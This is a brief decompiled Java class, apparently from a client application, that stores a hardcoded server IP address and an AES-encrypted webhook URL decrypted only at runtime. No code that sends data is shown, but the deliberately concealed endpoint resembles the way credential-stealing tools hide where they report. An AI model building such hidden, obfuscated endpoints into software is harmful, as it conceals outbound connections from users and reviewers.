/*
 * Decompiled with CFR 0.0.
 * 
 * Could not load the following classes:
 *  java.lang.Exception
 *  java.lang.Object
 *  java.lang.String
 */
package ru.levin.manager;

import ru.levin.protect.AES;

public class UrlManager {
    public final String host = "185.244.172.20";

    public final String webhookIdea() {
        String hook = "Pu11pRLGmzQ/jHzBizY9N0WIl4lkbqWLI06mVwVTlWgbqfxRTdM3R15WGOIlIOKNxH4Itr0oDmmU5UQK5AOBXTo2pgwOw4opfOomn/CH+FO+hKfmLKM0hfji3DJZEyETY7Ug6ZI4BgnK7xzrrD0CkvONZVcxZSZM9pE28Hk3CsM=";
        try {
            return AES.decrypt(hook);
        }
        catch (Exception exception) {
            return hook;
        }
    }
}

